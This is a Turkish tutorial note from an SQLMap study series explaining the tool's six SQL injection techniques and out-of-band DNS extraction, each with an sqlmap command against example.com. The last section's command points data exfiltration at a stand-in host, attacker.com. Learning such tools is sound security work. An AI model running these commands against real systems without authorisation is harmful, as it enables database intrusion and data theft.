---
title: "Bölüm 6 - Yaygın Saldırı Teknikleri"
ana-not: "[[00_SQLMap_İndeks]]"
tarih: 2026-12-19
aliases:
  - Yaygın Saldırı Teknikleri
  - SQLMap Teknikler
tags:
  - siber-guvenlik
  - web
  - sql-injection
  - sqlmap
---

# Bölüm 6 - Yaygın Saldırı Teknikleri

> 📚 [İndeks](00_SQLMap_%C4%B0ndeks.md)

SQLMap, SQL enjeksiyonunu altı teknikle dener. Hangi tekniklerin kullanılacağını --technique parametresine harfleri yazarak seçeriz; varsayılan değer altısını birden deneyen BEUSTQ'dur. Bir tekniği bildiğimizde (ör. tarama UNION ile çalıştığını gösterdiyse) yalnız onu seçmek, gönderilen istek sayısını ve süreyi azaltır.

| Harf | Teknik |
|---|---|
| `B` | Boolean-based blind |
| `E` | Error-based |
| `U` | UNION query-based |
| `S` | Stacked queries |
| `T` | Time-based blind |
| `Q` | Inline queries |

## Boolean-based Blind SQL Injection (B)
Sayfa sorgunun sonucunu göstermez, ama koşul doğru ve yanlış olduğunda farklı bir sayfa döner. SQLMap, AND 1=1 / AND 1=2 benzeri koşullarla bu farkı yakalar ve veriyi karakter karakter "doğru mu, yanlış mı" diye sorarak çıkarır. Sayfadaki farkı kendimiz belirtmek için --string (doğruyken sayfada geçen metin) ya da --not-string kullanılabilir.

**Örnek Kullanım**

```bash
sqlmap -u "http://example.com/vulnerable.php?id=1" --technique=B
```

## Error-based SQL Injection (E)
Uygulama veritabanının hata mesajlarını sayfada gösteriyorsa, SQLMap veriyi bu hata mesajlarının içine yerleştirerek okur. Blind tekniklere göre çok daha az istekle sonuç verir.

**Örnek Kullanım**

```bash
sqlmap -u "http://example.com/vulnerable.php?id=1" --technique=E
```

## UNION Query-based SQL Injection (U)
Sorgu sonucu sayfada gösteriliyorsa, UNION SELECT ile kendi sorgumuzun sonucunu sayfadaki sonuçlara ekleriz. SQLMap önce sütun sayısını (ORDER BY ya da NULL denemeleriyle) bulur. Sütun sayısı biliniyorsa --union-cols ile belirtilebilir.

**Örnek Kullanım**

```bash
sqlmap -u "http://example.com/vulnerable.php?id=1" --technique=U
```

## Stacked Queries SQL Injection (S)
Enjeksiyon noktasından sonra noktalı virgülle (;) yeni bir SQL ifadesi eklenir ve aynı istekte çalıştırılır. Böylece yalnız veri okumak değil, INSERT, UPDATE gibi komutlar çalıştırmak da mümkün olur. Her veritabanı ve programlama dili birden fazla ifadeye izin vermez; örneğin PHP'nin MySQL bağlantılarında çoğu zaman çalışmaz, Microsoft SQL Server ve PostgreSQL'de daha sık görülür.

**Örnek Kullanım**

```bash
sqlmap -u "http://example.com/vulnerable.php?id=1" --technique=S
```

## Time-based Blind SQL Injection (T)
Sayfa hiçbir koşulda değişmiyorsa, SQLMap koşul doğruysa veritabanını bekleten (SLEEP(5) gibi) payload'lar gönderir ve yanıtın gecikip gecikmediğine bakar. En yavaş tekniktir; bekleme süresi --time-sec ile değiştirilebilir. Ağ gecikmesi sonuçları bozabileceği için bu teknikte SQLMap çoklu thread'i kendisi kapatır.

**Örnek Kullanım**

```bash
sqlmap -u "http://example.com/vulnerable.php?id=1" --technique=T
```

## Inline Queries SQL Injection (Q)
Enjekte edilen değer, ana sorgunun içinde bir alt sorgu olarak çalıştırılır (ör. SELECT (SELECT ...)). Alt sorgunun sonucu sayfada göründüğünde veri doğrudan okunur.

**Örnek Kullanım**

```bash
sqlmap -u "http://example.com/vulnerable.php?id=1" --technique=Q
```

## Out-of-band SQL Injection
Out-of-band, --technique harflerinden biri değildir. Veritabanı sunucusu, sorgu sonucunu bizim kontrolümüzdeki bir DNS sunucusuna yaptığı sorguların içinde gönderir. SQLMap bunu --dns-domain parametresiyle destekler; alan adının DNS sunucusu SQLMap'in çalıştığı makine olmalıdır. Hedefin dışarıya DNS sorgusu yapabildiği ve diğer tekniklerin yavaş kaldığı durumlarda kullanılır.

**Örnek Kullanım**

```bash
sqlmap -u "http://example.com/vulnerable.php?id=1" --dns-domain=attacker.com
```

---
> 📚 [İndeks](00_SQLMap_%C4%B0ndeks.md)
